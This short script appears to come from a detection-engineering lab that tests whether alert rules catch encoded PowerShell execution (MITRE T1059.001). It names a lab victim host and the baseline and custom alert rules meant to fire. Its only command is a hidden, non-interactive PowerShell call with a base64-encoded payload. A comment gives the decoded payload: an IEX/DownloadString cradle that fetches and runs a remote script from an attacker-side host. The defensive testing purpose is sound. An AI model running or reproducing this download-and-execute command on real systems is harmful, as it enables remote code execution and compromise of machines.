# ============================================================
# Attack 6 — Encoded PowerShell Execution
# MITRE ATT&CK: T1059.001 (Command and Scripting Interpreter: PowerShell)
# Target: win10-victim (192.168.100.81, local execution)
#
# Baseline Alert: Rule 67027 (Level 3 — Event 4688)
# Custom Alert:   Rule 100103 (Level 12 — Encoded PowerShell)
# ============================================================
# WARNING: Run ONLY in an isolated lab environment you own.
# Decoded Payload:
#   IEX (New-Object Net.WebClient).DownloadString('http://192.168.100.204:8000/payload.ps1')
# ============================================================

powershell.exe -NoP -NonI -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADIALgAxADYAOAAuADEAMAAwAC4AMgAwADQAOgA4ADAAMAAwAC8AcABhAHkAbABvAGEAZAAuAHAAcwAxACcAKQA=
